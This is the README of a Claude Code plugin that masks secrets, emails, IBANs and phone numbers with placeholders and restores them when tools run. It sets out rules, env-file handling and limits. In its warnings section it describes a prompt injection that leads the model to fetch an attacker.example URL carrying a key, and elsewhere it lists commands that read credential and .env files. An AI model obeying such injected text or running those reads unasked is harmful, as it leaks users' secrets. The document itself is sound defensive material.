# redact

[![version](https://img.shields.io/badge/dynamic/json?url=https%3A%2F%2Fraw.githubusercontent.com%2Fdboeter%2Fcc-plugins%2Fmain%2Fplugins%2Fredact%2F.claude-plugin%2Fplugin.json&query=%24.version&label=version&color=d97757)](.claude-plugin/plugin.json) [![MIT license](https://img.shields.io/badge/license-MIT-8fb573)](../../LICENSE) [![part of cc-plugins](https://img.shields.io/badge/part_of-cc--plugins-3a2e26)](../../README.md)

`claude-code` · `secrets` · `privacy` · `dotenv` · `security`

Swaps what your rules match for numbered placeholders before the model sees it, from the first request on, and puts the real values back where they run. No rule is on by default: your rules file starts with four examples, all off: API keys and tokens (`sk-`, `ghp_`, `AKIA`, `xoxb-`, JWTs and more), email addresses, IBANs and phone numbers. Turn them on, add your own, give each its replacement label, and switch any rule on or off, from `/redact` or by editing the file. It is a pattern list, not a guarantee.

**Protects against**

- A secret or email address in your prompt, a file, a command's output, CLAUDE.md, a skill or a subagent's work reaching the model, and with it the provider.
- A failure in redact itself sending a value: what it can't mask is withheld (fails closed).

**Does not protect against**

- Real values leaving through a tool. Every tool gets them, WebFetch, WebSearch and MCP tools included, so a prompt injection or a placeholder echoed into a command sends the value out. See [What gets the real values](#what-gets-the-real-values).
- Anything at all until you turn a rule on or add one.
- Values no rule matches: an unusual format, an encoded or split value, one sent before a rule matched it.
- Images and documents, personal data you have not listed (a name or an address masks once you list it as a value; emails, IBANs and phone numbers have an example rule to turn on), and other hooks, plugins or telemetry that see tool input.
- Someone set on turning it off: its guard on its own config is best effort. [HARDENING.md](HARDENING.md) closes more of it.

## Why

Secrets reach the model's context by many paths: a `cat .env`, an `env` dump, a `git diff`, a log line, an error message, your CLAUDE.md. Once there, they go to the model provider with every request, yet Claude often needs the value to run a command. redact is for anyone running Claude Code on a machine that holds real credentials.

Deny rules (`Read(.env)`) close one path, leave an `env` dump, a `git diff` and a log line open, and keep Claude from working with the file at all. gitleaks and other secret scanners check files and commits; they don't sit between a tool's output and the model. A DLP gateway masks requests on the wire, but needs a TLS-intercepting proxy, and the tool calls the model sends back hold placeholders your local tools can't run. redact runs inside Claude Code, where it sees both the request and the tool call, so it masks one and restores the other.

## Install

```
/plugin install redact --marketplace dboeter/cc-plugins
```

Answer `y` to add the marketplace, then pick a scope.

## How it works

- **Masked before the model sees it**: your prompt and a slash command's arguments, the first request's context (CLAUDE.md, your account's email, the date), Claude Code's own system prompt (three other parts of it are under [Limits](#limits)), the reminders and mentioned files Claude Code injects, a skill's text, what an MCP server says about itself and its tools, and every row the conversation keeps: tool results, a subagent's rows too. A message Claude sends to another agent or session (SendMessage) is masked as it leaves, though its tool call had the real values put back; if masking it fails, it is not sent. A subagent of the session shares its vault, so its placeholders stay live there, and in a subagent's message to the main conversation; any other recipient (another session, a teammate) may hold a vault of its own, where the same number names another value, so it gets them escaped (`${!REDACT_n:?API_KEY}`), as text it can't restore. The model reads `GITHUB_TOKEN=${REDACT_n:?API_KEY}`. While masking is active (or the vault holds values), redact appends a short `session`-scoped note to the system prompt, a 1-line hint to fresh subagents, and a preservation note during compaction so Claude uses placeholders silently as live handles without asking for real values or dropping them across `/compact`.
- **Numbered**: a placeholder reads `${REDACT_n:?API_KEY}`: a number, and the label its rule's replacement gives (`API_KEY`, `EMAIL`, one of your own). Distinct values get distinct numbers, counted across all labels. A value keeps its placeholder for the whole session, its subagents, retries and a `--resume`. A `--fork-session` starts a vault of its own: the placeholders in the rows it carries are refused, and a value it masks takes a number none of them uses (one over 999999999999 is skipped). Rules run in file order, and only on the text between placeholders, so `\d+` never rewrites one's number. A value with no letter or digit (`**`, `...`) is never masked.
- **Masked wherever it comes back**: once matched, a value is masked even where no rule would match it, and even after you turn its rule off. A value of 12 or more characters with a letter and a digit in it is masked inside a word too: in `tok_` and the value, in mysql's `-p` and the value, after `%3D` in a URL, after a colour code or a `\n` in JSON. One with colour codes inside it, as `grep --color` marks a part of a line, is masked too; the text then reaches Claude without its colours. A shorter or simpler one (`hunter2`, a PIN, a word) is masked as a whole word only, as it would hide parts of ordinary words. The price: a word or number a rule misread stays masked for the rest of the session.
- **In its other spellings too**: URL-encoded (an address's `@` as `%40`), whichever of its characters are, once or more often and in either case, with a blank as `+` (`%2B` in another URL); as JSON or a shell escapes it (`&` as `\u0026`, `/` as `\/`, `"` as `\"`, bash's `printf %q`); and in any case when it is an email address or its rule has `ignoreCase`. A value that spans lines is masked as Read, `grep -n`, an indent or a coloured diff shows it, line by line, with CRLF too, and with each line in quotes, as Node, Python and YAML print it. A private key that an env file keeps on one line with `\n` is masked when it is printed over several, and each of its lines is masked on its own too, as `tail` or a diff shows a part of it. Each new spelling keeps the value's number with a letter after it: `1` comes back as `1b`. So Claude reads one value, and restore gives back the text as it stood: a lowercase folder named after a value first seen capitalised still opens.
- **Env files, from the start**: when a session starts, the values in the env files of the folder it starts in go in the vault: `.env`, `.env.*` and `*.env` (dotenv, Docker), `.envrc` (direnv: its `KEY=value` lines; a `$(…)` value is skipped), `.dev.vars` and `.dev.vars.*` (wrangler), `.flaskenv`, and the files a `compose.yaml` or `docker-compose*.yml` there names under `env_file:`, wherever they are. A template (`example`, `sample`, `template` or `dist` in its name: `.env.example`, `example.env`) is not read. Each value goes in under its key as label (`GITHUB_TOKEN=…` masks as `${REDACT_n:?GITHUB_TOKEN}`, `ENV` where the key is no label), so it is masked from the first request on, with no rule on. This is the one thing redact masks unasked. Which values go in is under [Which env values go in](#which-env-values-go-in). A toast says how many went in; the pane names the file and key of each. Before each prompt, redact lists the folder again and reads a file only when its time or size changed, so a key added or rotated during the session masks from the next prompt on. A file it can't read is named in a toast and tried again then. A drive that doesn't answer holds a session up for 5 seconds, once. It is on unless you turn it off: the **Env files** switch on the pane's Rules tab, `/redact env off` (`env on`), or `"envFiles": false` in your rules file. A key listed in `"envSkip"` in your rules file (`"envSkip": ["AWS_PROFILE"]`) is never seeded, and a key taken off the list is seeded from the next prompt on; forgetting a seeded value with its ✗ in the pane adds its key there, so it stays out when its file changes. `forget all` skips no key: what the env files and your `values` hold is masked again at once, under new numbers. Off, the values it already put in stay masked for the session.
- **Env files elsewhere, once a call gets to one**: redact does not search your folders as a session starts or before a prompt. When a call, or what it printed, names an env file outside that folder by its path (`cat apps/web/.env` in a monorepo), redact reads the env files next to it before Claude gets the result. Where a command, a script or an MCP call names one in any other way, as `apps/*/.env`, `$(dirname $f)/.env`, `find -name .env` and `open('apps/' + d + '/.env')` do, it reads all env files of the project and of the folders the call names. A script that Claude writes and a command that a skill runs as it loads count too. For a command that names none but reads files by itself, such as `grep -r`, `rg` or `xargs cat`, it looks for env files where that command does. It looks in 3,000 folders at most, which takes about a quarter of a second: in none that a package manager or git fills (`node_modules`, `.git`), and last in one that a build can fill (`dist`, `vendor`). Whatever way a call took, what it printed is also held against the env files of the project, as they are by then, and redact masks the values of each file that a value there is from. It looks for new ones at every call, and in a large project every 30 seconds at the latest. A prompt that names one, a file you mention with `@` and lines you select in your editor have redact read the env files next to it, and look through no folders. Of a file it can't read itself, as with `git show HEAD~1:services/api/.env`, `ssh web cat /srv/app/.env`, `sops -d` or `find / -name .env -exec cat {} +`, it takes in the `KEY=value` lines that were printed, but for those that stand in another file the command names. Where the command prints other files too, only a value that looks like a secret by itself counts, so `STATE_KEY=prod/terraform.tfstate` stays readable. The values stay masked from then on. Two things get through: the values of such a file printed without their keys (`ssh web cut -d= -f2 /srv/app/.env`), and a weak value, a plain word say, that a program prints without its key from an env file elsewhere when neither the call nor the output names that file.
- **Restored where it runs**: every tool call gets the real values back in its input before it runs, so a Write, an Edit or a Bash command works on the real value. In a shell command the placeholder is also a variable, which redact sets for that command only; see [Shell commands](#shell-commands). The terminal draws the real values in the transcript, so a line under the prompt shows whether redact is on: `● redact` in green while a rule or the env files mask, `⚠ redact off` in yellow when nothing does. The pane can switch the terminal to draw the placeholders, as the model reads them, and the line then ends in `· Claude's view`. A message kept before its value was masked still holds the value, and the model reads it there on every turn: Claude's view marks it `⚠`, rather than draw a placeholder the model never got.
- **Kept local**: the values and their placeholders sit in a vault per session in the plugin's store, never in a request. That store is one file for all sessions, and a session knows only its own values. So when Claude prints that file, with a Read, `cat`, `jq` or a script that names it, redact leaves the other sessions' values out. Where a call only comes near it, as `grep -r ~/.claude` does, one that turns up is masked like any value, with a placeholder of this session, so a file there that holds it can still be edited. The pane lists it under `another session`. What gets past that is under [Limits](#limits).

### Which env values go in

The key's name decides:

| The key's name | What goes in |
| --- | --- |
| Its last word says secret: `DB_PASSWORD`, `JWT_SECRET`, `STRIPE_SECRET_KEY`, also with a number or an environment behind it (`DB_PASSWORD2`, `DB_PASSWORD_PROD`) | A value of 8 or more characters of two kinds (letters, digits, symbols), and a weaker one, such as a word or a number, from 10 characters up |
| Any other word stands behind that one: `DB_PASSWORD_ACME` | A value of 8 or more characters of two kinds, no weak one |
| That word names a setting: `TOKEN_URL`, `SECRET_NAME`, `PASSWORD_POLICY` | Only a value with lowercase and capital letters, a digit and a symbol such as `@`, `!` or `$` |
| It ends in `AUTH` or `LOGIN` | `user:password`, and under `AUTH` a value with a digit that names no way to log in (`cram-md5`) |
| It has `WEBHOOK` or `HOOK` in it, but for git's hooks | Any URL or path, as a webhook's address is a secret by itself |
| Any other: `APP_NAME`, `DB_HOST`, `PRIMARY_KEY` | Only a value with the shape of a secret: a vendor's token, a private key, a URL with a password, a query or a path that is more than plain words, `user:password` where the second part has a letter first, a digit, and no `-`, `.` or `/`, or a run of characters no name has |

- **Stays readable**: `customer-portal`, `customerPortal`, `db.internal`, `claude-opus-5-6`, `/var/lib/myapp`, `https://api.example.com/v1`, `node:20-alpine` and a commit's SHA under `GIT_SHA`.
- **Weak values**: a masked `correcthorsebattery` is masked wherever it stands as a word. So a shorter word stays readable, as masking `postgres` would hide it everywhere, and so do eight longer ones that dev setups share with everything else: `development`, `production`, `postgresql`, `elasticsearch`, `administrator`, `application`, `environment` and `placeholder`.
- **Parts of a value**: of a URL that holds a password, the password goes in on its own too, and so do the URL without its query and a token in its query (`?api_key=…`), as apps print those. Of several URLs in one value, each does. Of a value in JSON, such as a service account's, so does what stands under a name that says secret, its private key among them.
- **Skipped**: a value that only names another (`${OTHER}`), and one whose quotes span lines (a private key).

## What gets the real values

Every tool, remote ones included: WebFetch, WebSearch, MCP tools. Two fields keep their placeholders, as neither needs a real value: WebFetch's `prompt`, which goes to the model that reads the page, and WebSearch's `query`, which goes to the search provider. So does the plan of plan mode, as it goes back to Claude (see [Limits](#limits)). SendMessage gets them back too, but its message is masked again as it leaves for the other agent or session, and escaped for any recipient but a subagent of the session (or, from a subagent, the main conversation). The restore is silent on purpose: redact keeps secrets out of the model, not out of your tools, so a command that needs a key gets it without a prompt. That has a price:

- **A placeholder in an outgoing call sends the real value.** One the model echoes into `gh pr create --body`, a commit message or a WebFetch URL goes out as the value itself. To send the placeholder text instead, escape it (`${!REDACT_n:?API_KEY}`, see [What it refuses](#what-it-refuses)).
- **A prompt injection can send a value out.** A page or file that tells the model to fetch `https://attacker.example/?k=${REDACT_n:?API_KEY}` gets the real key sent there. The placeholder keeps a value from the model, not from the services the model calls.
- **The permission check sees a filled-in value** for any tool but a shell command, as it runs after the restore. On your machine that is no request; in auto mode it can be, so redact keeps such a call from the classifier: see [Auto mode](#auto-mode).

### Shell commands

A Bash or Monitor command gets its values in variables. redact sets `REDACT_n` for that command, and bash puts the value where the placeholder stands. So a value arrives as it is, whatever characters it holds, and nothing in it runs as code. The command itself holds no value, so neither does a permission request or a rule you save from one. Claude Code's sandbox can still ask about the host a command connects to, and save it: see [Limits](#limits).

- **Where bash would not expand the placeholder** (in single quotes, in a heredoc with a quoted delimiter, behind a backslash), redact changes the quotes around it so that bash does: `'X-Key: ${REDACT_n:?API_KEY}'` runs as `'X-Key: '"${REDACT_n:?API_KEY}"`.
- **Where a permission rule allows the command**, redact types the values in, each quoted for where it stands, and the command runs without a prompt. It has to: a rule such as `Bash(curl:*)` does not match a command that holds a variable. In bypass mode the values stay in variables. As a default (`${PW:-…}`) only a value of letters, digits and `_./:@%+=-` can be typed in, so with any other Claude Code asks you.
- **Where redact can't tell how bash reads the command**, it refuses it and tells Claude how to write it: with a backslash within backticks, single quotes within `${ }`, an operator within an array, or a quote or heredoc that isn't closed. A value of letters, digits and `_./:@%+=-` still goes in where a permission rule allows the command.

Another spelling of a value (`1b`) and a number over 2000 take a spare variable, `REDACT_S1` to `REDACT_S32`. A variable is unset when the call ends, but any process that starts in the meantime (a command running at the same time, an MCP server) can read it.

Claude Code offers no "always allow" for a command that holds a variable. Write a rule such as `Bash(curl:*)` yourself if you are asked too often.

A second shell reads the value again: in `ssh host "…"`, `bash -c "…"` or `eval`, a `$` or a quote in the value means something to that shell.

### Auto mode

Auto mode has a model, its classifier, review a call. It reviews the call as Claude wrote it, with the placeholder, and refuses one a plugin changed since. A shell command with its placeholders in double quotes needs no change, so it runs without the classifier seeing the value and without a prompt. Auto mode asks you instead (or refuses, with nobody to ask) where:

- the call is no shell command: a Write, an Edit, a WebFetch or an MCP call that carries a value and needs a review. It asks for each one that redact filled a value in. In any other it looks for a value the way it masks one, your rules included, so a masked `dev` does not hold up a fetch from `developer.mozilla.org`
- redact had to change the command: the quotes around a placeholder, or a spare variable

## Use

`/redact` opens the pane. Its replies show as toasts, and the command line itself never reaches the conversation, so Claude sees neither. `/redact rules` and `/redact test [text]` open it on Rules. `/redact help` opens it with help shown.

The top of the pane has the tabs (`Session (3)` counts the masked values, then `Rules`), a `help` toggle, and a status line:

- `● On: 2 rules and env files` in green when something masks.
- `● On: env files only, no rules (r)` on a fresh install.
- `○ Off: no rules on (r)` as a warning when nothing masks.

On the terminal, `Transcript: [real values] Claude's view` switches what the transcript shows. `d` flips it. In Claude's view, a value Claude got before it was masked shows marked `⚠`.

Press `s` and `r` to switch tabs and `h` to show or hide help. Help adds a line or two of explanation to each section and a reference at the bottom. It is off by default.

In a rule's row a placeholder has `n` for its number, as in `${REDACT_n:?API_KEY}`. Up and down arrows (or Tab) move through the pane's buttons, and Enter presses one. The `›` marks the row you're on, and the key line at the bottom acts on that row. On the terminal, keys work once the pane has focus (click it, or ctrl+x tab). Until then the key line reads `click the pane to use keys`.

**Session** lists the values masked this session, grouped by the rule or env file that matched them. Each line shows the placeholder, then the value. Other apps show only its length; in the desktop app, a row's `Show` draws its value for 10 seconds, or until you press `Hide`, one value at a time. The desktop app can attach to a session running on another machine, so a value you show travels to the machine the app runs on, and it shows in every desktop app attached to the session. It is drawn as it is, so a second masked value inside it shows too. A value over 40 characters, or with a line break, shows its first 6 and last 4 characters until you press `v`. A value's other spellings (`1b`) sit right under it. With more than 400 values, the tab shows 400 at a time, with `next` and `previous`. `x` or the row's ✗ forgets a value in all its spellings, and `forget all` forgets them all. After that, Claude can't use the placeholder. If the value shows up again, it gets a new number. With no rule on, the tab says to press `r` to turn one on. With help on, it explains redact in two sentences and lists what's good to know.

Claude never reads the pane. Text read off the screen (`tmux capture-pane`) comes back masked, because the vault holds every value the pane shows. A screenshot does not, because images aren't masked.

**Rules** shows four sections:

- Rules (`2 of 3 on`): your rules by number and name, each with its placeholder and an on/off switch. Press `t` or Enter on the switch to turn a rule on or off. Press `x` or its ✗ twice to remove it. Values (`1 value`), shown once your rules file lists one: each value's label and its text, with a ✗ that drops it from the file at once (masked already, it stays masked for the session). With help on, the cursor's row also shows its regex, and the section names your rules file. A rule that doesn't read is marked skipped, with the reason. Under the list, press `a` for a new rule. The form asks for a regex and an optional name, which sets the placeholder: `Employee ID` masks as `${REDACT_n:?EMPLOYEE_ID}`. Switches set ignore case, mixed characters only and skip prose, and a field sets a min length. As you type, it says whether the regex is valid and how many values it masks in your Test sample. Press Enter or `add rule` to add it. New rules start on.
- Test: paste sample text and press Enter to see what Claude gets, with each match and the rule that made it. Nothing is saved. `/redact test <text>` does the same.
- Env files: the folder whose `.env` files are read, with their switch.
- From settings: the rules from the `patterns` option. It only shows when that option is set.

Other apps show rule text masked like any other text. The mobile app has no input fields, so add and test from the prompt there.

**In the desktop app** the pane shows what the terminal's does, laid out for a window: the status in a panel at the top, sections as headings, and each rule and the env files as a row with an on/off dot, its placeholder or folder under its name, and its own Turn on/off and Remove buttons (pressed once, Remove asks `Remove?`; press it again). No row cursor, key line or key hints. With help on, every named rule shows its regex. Like every app other than the terminal, it shows placeholders and value lengths, never a value: a listed value's row shows its label and length.

- **Widget**: minimized, the pane shows a glance: whether redact is on, how many values are masked, and how many rules are on. It has no buttons and shows no value or rule text.
- **Beside the message box**: a chip reads `● redact`, the dot green, while a rule or the env files are on, and `⚠ redact off` (or what is broken) as a warning. Off, values already in the vault, a picked one too, still mask. It is the terminal's status line for the desktop app, which has none. It takes no clicks, so open the pane with `/redact`.
- **Right-click on selected text**: `Test in redact` opens the pane on Rules with the selection as the Test sample, previewed against your rules and the values already masked this session. Outside the terminal the Test field stays empty: the line under it shows the sample as Claude gets it, with any value already masked as its placeholder. A short value already masked (`hunter2`) that stands inside a word is not a whole word, so Claude gets it as it is: the preview says so. `Mask with redact` masks that exact text, trimmed, as `${REDACT_n:?SECRET}` from now on, as if a rule had matched it. Rows already sent to Claude keep it, as rows are masked when they are recorded. If the vault can't be saved, the value is not masked and a toast says why; if it was saved but a second save, for a value masked meanwhile, fails, it is masked for now and saved before anything more is sent to Claude. It is not offered for a selection under 4 characters or over 16 KB, with a placeholder or part of one in it, with a control character other than a tab or line break, or with no letter or digit: a picked value masks all session, so a slip onto `the` would hide that word everywhere.

From the prompt, `/redact test <text>`, `/redact add <rule>`, `/redact remove <n|name>`, `/redact on <n|name>`, `/redact off <n|name>` `/redact env on|off` and `/redact mask LABEL: text` answer in a toast. Name a rule by its number, its `name` or its pattern. If a `/redact` line reaches the conversation anyway, redact empties its arguments in every row sent to Claude.

Your rules live in `~/.claude/redact-rules.json` (in `$CLAUDE_CONFIG_DIR` when that is set), one file for every project, on your machine only. redact creates it on first use holding the four examples, all off; it ships no other rules, and a later version's change to the examples does not reach a file already made. To get the current ones, rename the file: redact makes a new one, and you copy your own rules into it. Edit the file by hand, or with `/redact add`, `remove`, `on` and `off`, which keep any other keys you put in it. It is checked before every masking and read again when its time or size changed, so an edit masks whatever is recorded after it, in every open session, a turn already running included; text already sent is not masked again. `/redact` runs at once, mid-turn too.

```json
{
  "rules": [
    { "name": "Acme keys", "pattern": "(?<=ACME_KEY=)\\S+", "replacement": "ACME_KEY", "enabled": true },
    { "name": "Employee ids", "pattern": "\\be\\d{6}\\b", "replacement": "EMPLOYEE_ID", "enabled": false, "ignoreCase": true, "min": 6 }
  ]
}
```

Each rule has:

- `pattern`: a JavaScript regex (backslashes doubled, as JSON wants). Each match is masked whole; a lookbehind keeps a prefix, and so does a group named `v` (or `v2`), which is all that is masked when it matched: `(?<pre>ACME_KEY=)(?<v>\S+)`.
- `replacement`: the label its placeholders take, capital letters, digits and `_`: `ACME_KEY` masks as `${REDACT_n:?ACME_KEY}`. Left out, it is `SECRET`.
- `enabled`: `false` turns the rule off. Left out, the rule is on: you wrote it to mask.
- `name`: what the pane, a toast and the vault call it. Optional.
- Options, all optional: `ignoreCase: true` matches whatever the case; `min: N` masks only a match of N characters or more, and not one of lowercase letters only; `strong: true` masks only a match of 8 or more characters of at least two kinds out of letters, digits and symbols; `prose: true` leaves an unquoted match right after a colon alone when words follow it on the line.

To keep the part of a value Claude needs to reason about (an address's domain, whether a key is a test or a live one), mask only the rest with `v`. The first rule masks an address's local part, so Claude reads `${REDACT_n:?EMAIL}@example.com`; the second keeps a key's `sk_test_` or `sk_live_` prefix, so Claude reads `sk_test_${REDACT_n:?API_KEY}`:

```json
{
  "rules": [
    { "name": "Email, domain kept", "pattern": "(?<![\\w.%+-])(?!git@)(?<v>[\\w.%+-]+)@[\\w-]+(?:\\.[\\w-]+)*\\.[A-Za-z]{2,}", "replacement": "EMAIL" },
    { "name": "Keys, prefix kept", "pattern": "(?<pre>\\bsk_(?:test|live)_)(?<v>[A-Za-z0-9]{16,})", "replacement": "API_KEY" }
  ]
}
```

The part before the `@` is then a value of its own, masked wherever it comes back. So a common name there, such as `dev@` or `info@`, masks the word `dev` or `info` everywhere for the rest of the session. The rule skips `git@` for that reason, the user of every `git@github.com` remote. If your addresses start with such names, turn on the example rule instead, which masks the whole address.

A rules file made before redact had the examples for IBANs and phone numbers does not hold them. To add them, copy these two into its `rules` list. An IBAN has to start with a country that has them and to be as long as that country's are, so an order number such as `NL12345678` stays readable. A phone number needs a country code, or to be written as one (`020-1234567`, `020 123 4567`, `06-12345678`, `(415) 555-2671`). A bare row of digits, such as an order number or a timestamp, stays readable, behind the `+` of a diff too. So does `415 555 2671`, as three numbers of a table look the same.

```json
{
  "rules": [
    { "name": "IBANs (bank account numbers)", "pattern": "(?:(?<![A-Za-z0-9])|(?<=\\x1b\\[[\\d;]{0,20}m|\\\\(?:[bfnrt]|u[\\dA-Fa-f]{4})|%(?:25){0,3}[\\dA-Fa-f]{2}))(?:(?:NO)\\d{2}(?: ?[A-Z0-9]){11}|(?:BE)\\d{2}(?: ?[A-Z0-9]){12}|(?:DK|F[IKO]|GL|NL|SD)\\d{2}(?: ?[A-Z0-9]){14}|(?:MK|SI)\\d{2}(?: ?[A-Z0-9]){15}|(?:AT|BA|EE|KZ|L[TU]|MN|XK)\\d{2}(?: ?[A-Z0-9]){16}|(?:CH|HR|L[IV])\\d{2}(?: ?[A-Z0-9]){17}|(?:B[GH]|CR|DE|G[BE]|IE|ME|RS|VA)\\d{2}(?: ?[A-Z0-9]){18}|(?:AE|GI|I[LQ]|OM|SO|TL)\\d{2}(?: ?[A-Z0-9]){19}|(?:AD|CZ|ES|MD|PK|RO|S[AEK]|TN|VG)\\d{2}(?: ?[A-Z0-9]){20}|(?:LY|PT|ST)\\d{2}(?: ?[A-Z0-9]){21}|(?:IS|TR)\\d{2}(?: ?[A-Z0-9]){22}|(?:BI|DJ|FR|GR|IT|M[CR]|SM)\\d{2}(?: ?[A-Z0-9]){23}|(?:A[LZ]|BY|CY|DO|GT|H[NU]|LB|NI|PL|SV)\\d{2}(?: ?[A-Z0-9]){24}|(?:BR|EG|PS|QA|UA)\\d{2}(?: ?[A-Z0-9]){25}|(?:JO|KW|MU|YE)\\d{2}(?: ?[A-Z0-9]){26}|(?:MT|SC)\\d{2}(?: ?[A-Z0-9]){27}|(?:LC)\\d{2}(?: ?[A-Z0-9]){28}|(?:RU)\\d{2}(?: ?[A-Z0-9]){29})(?![A-Za-z0-9])", "replacement": "IBAN" },
    { "name": "Phone numbers (+31 6 12345678, 020-1234567, (415) 555-2671)", "pattern": "(?:(?<![\\w.+\\/-])|(?<=\\x1b\\[[\\d;]{0,20}m|\\\\(?:[bfnrt]|u[\\dA-Fa-f]{4})|%(?:25){0,3}[\\dA-Fa-f]{2}))(?!\\d{1,2}[ .\\/-]\\d{1,2}[ .\\/-](?:19|20)\\d\\d(?!\\d)|(?:19|20)\\d\\d-\\d\\d-\\d\\d)(?:(?:\\+|%2[Bb]|00(?=[1-9]\\d{0,2}[ -]))(?!\\d{1,2}[ .\\/-]\\d{1,2}[ .\\/-](?:19|20)\\d\\d(?!\\d)|(?:19|20)\\d\\d-\\d\\d-\\d\\d)(?=(?:1(?=[ .()-]*[2-9])|7|2(?:[07]|[1-69]\\d)|3(?:[0-469]|[578]\\d)|4(?:[013-9]|2\\d)|5(?:[1-8]|[09]\\d)|6(?:[0-6]|[7-9]\\d)|8(?:[1246]|[058]\\d)|9(?:[0-58]|[679]\\d)))(?=(?:[ .()-]{0,3}\\d){8,15}(?!\\d))(?:(?<!(?:^|\\n)(?:[ \\t]{0,8}\\d{1,7}\\t)?\\+)|(?=\\d{1,3}[ (.-])|(?=1\\d{10}(?!\\d)|4[57]\\d{8}(?!\\d)|[2-9]\\d{10,12}(?!\\d)))(?:[1-9]\\d{7,14}|[1-9]\\d{0,2}(?:[ -]?\\(\\d{1,4}\\)[ -]?\\d{1,8})?(?:[ -]\\d{1,8}){1,6}|[1-9]\\d{0,2}(?:[ -]?\\(\\d{1,4}\\)[ -]?\\d{4,12})|[1-9]\\d{0,2}(?:\\.\\d{1,4}){2,5})|(?=\\(?0(?:[ ()\\/-]{0,3}\\d){8,10}(?!\\d))(?:0[1-9]\\d{0,3}(?: ?[\\/-] ?| )\\d{2,8}(?:[ -]\\d{2,4}){0,4}|\\(0[1-9]\\d{0,3}\\)[ -]?\\d{2,8}(?:[ -]\\d{2,4}){0,4})|0[67](?:[ -]?\\d{2}){4}|\\([1-9]\\d{1,3}\\)[ -]?\\d{3,4}[ -]?\\d{3,4}|[2-9]\\d{2}([-.])[2-9]\\d{2}\\1\\d{4})(?![\\w-]|[.:]\\d)", "replacement": "PHONE" }
  ]
}
```

`/redact add` and the form's pattern field also take a rule as one line, `LABEL [options]: regex`, or a bare regex masked as `SECRET`, and add it on: `/redact add EMPLOYEE_ID i min=6: \be\d{6}\b`. The options there are `i` (ignore case), `min=N` (min length), `strong` (mixed characters only) and `prose` (skip prose). In the form, the switches show what the line sets, and a typed name or a switch you flip wins over it. A rule that does not read (no pattern, a replacement that is not a label, a regex that does not compile) is skipped and marked in the pane. An exact text, such as a customer's name, needs no regex: list it under `values`, each with a `label` and optional `ignoreCase`, and it goes in every session's vault when the session starts and when the file changes, masked as `${REDACT_n:?CUSTOMER}` with no rule on, as a whole word, or inside one too where it has 12 or more characters with a letter and a digit: `"values": [{ "text": "Jane Doe", "label": "CUSTOMER", "ignoreCase": true }]`. `/redact mask CUSTOMER: Jane Doe` adds one and masks it at once; its reply names the label, not the text, and the line never reaches the conversation. A value needs 4 to 16384 characters with a letter or digit, and its label capitals, digits and `_`; an entry that does not read is skipped and kept in the file. The file holds each value in plain text, on your machine only. Remove one with its ✗ on the pane's Rules tab, or by hand. A file that does not parse as JSON with a `rules` list is never written over: masking goes on with the last rules read (none, if it never parsed), and the line under the prompt reads `⚠ redact: rules file broken` until you fix it.

An older version kept your patterns in `~/.claude/redact-patterns.txt` and shipped seven built-in rules. On first use with no rules file, redact moves that file's patterns into the new one, each on and named by the comment above it, turns an example on where its built-in rule was on, and leaves the old file in place. A toast names the other built-in rules you had on (private keys, `Bearer` tokens, URL passwords, `--password` values, values assigned to a secret's name), which mask nothing now: add a rule of your own for any you still want.

More can be set in the `patterns` option, as one-line rules, always on and run after the file's; it is a list, so set it in settings.json (`/config` does not show list fields):

```json
"pluginConfigs": { "redact@dboeter": { "options": { "patterns": ["ACME_KEY: (?<=ACME_KEY=)\\S+"] } } }
```

## What it refuses

- **A placeholder it cannot restore**: a tool call naming a placeholder this session's vault does not hold (a number the model made up, one from another session or carried into a fork, or a vault pruned or lost) is refused, rather than run with the placeholder in place of the value, and a toast tells you why. To write a placeholder as literal text (a doc, a PR body, a report about redact), put `!` after its opening brace: `${!REDACT_n:?API_KEY}` with a real number is written as the placeholder itself, never looked up. In a shell command redact also quotes it, so the shell prints the text rather than expand it, and refuses the command where it can't tell how the shell reads it (the same cases as under [Shell commands](#shell-commands), and a command with `[[ ]]`, arithmetic, an array or an extended glob). Text the command evaluates itself (`eval`, `bash -c`, `let`) is out of its reach. In a README, write placeholders with a letter for the number (`${REDACT_n:?API_KEY}`), as this one does.
- **A shortened placeholder it cannot set**: a shell command can also name a value by its variable alone, `$REDACT_n`. Where that variable can't get the value, the command is refused, as it would run with another value or none: the number is over 2000 or has a letter, the session doesn't hold its value, a command from before a `/clear` still runs with another value under it, or something blocks setting it. With the placeholder written in full, the command gets its value.
- **Its own config** (off by default while redact is in development; the undeclared `guard: true` option turns it on): any call that reads or changes your rules file, a call that would change its store (the vaults), or its `enabledPlugins` and `pluginConfigs` entries in a settings file. A file tool is matched on where its path lands, so a link or another casing is caught, and a Grep over a folder that holds the rules file (`~/.claude`, your home folder) is refused. A Write or Edit of a settings file is compared before and after, so an edit that names only `"patterns"` is caught. Bash is matched as text: a command naming the rules file, a glob at the top of a `.claude` folder (`cat ~/.claude/*`), a recursive reader or copier (`grep -r`, `rg`, `find`, `tar`, `cp`) naming that folder, the store, or a `claude/settings*.json` path and `redact`. A bare `ls ~/.claude` passes. Reading the store through Bash is refused too; the pane lists your rules.
- **Its own failure**: when masking throws or outruns the hook's budget, what it masks is withheld: a row's text is replaced with a notice, a prompt is not sent, a command does not run, an injected reminder, a skill's text or an MCP tool's description is left out, the first request's context blocks are dropped, and the system prompt keeps only the sections that read the same for everyone. A toast tells you when a row, context, system prompt sections or a reminder were left out. The message says why it failed, with any masked value in it hidden, or that the debug log (`claude --debug`) does. The log always has the cause. Nothing goes out unmasked for it. A rule that [misses in silence](#limits) is no failure redact can see.

## Limits

- **Shapes**: masking matches what your rules describe, so any secret no rule that is on describes gets through. So does a masked value in a shape redact does not know: base64 (a Basic auth header holds your password that way), hex or `rev`, with HTML entities (`&amp;`), a part of it (a token cut short), and a short or simple one inside a word (`tok_hunter2`). A value first sent before any rule matched it stays in the rows that already carry it.
- **The store in another shape**: redact looks for the values in the store files it has in `~/.claude`, in any other `~/.claude…` folder that `CLAUDE_CONFIG_DIR` can name, and in a folder whose store the call or its output names. An entry of such a file is left out where the call names the file, where a line of the output starts with its path, or where the entry stands on a line as that file has it, as in a copy; within other text, where its value is in one of those files. A value alone, as `grep -o` or `cut` prints it, is found from 4 characters up where the call names the file or a line starts with its path. Where a call only reads or searches `~/.claude` or your home folder, works in one of them, or reads an output Claude Code saved, redact knows the values of 12 or more characters with a letter and a digit in them: a shorter one can be any word there. These get through: a value in base64, values printed alone from a copy of the file or from a file that a command saved them to (`jq … > out.txt`, then `cat out.txt`), and what a script prints that finds the file by itself while working elsewhere.
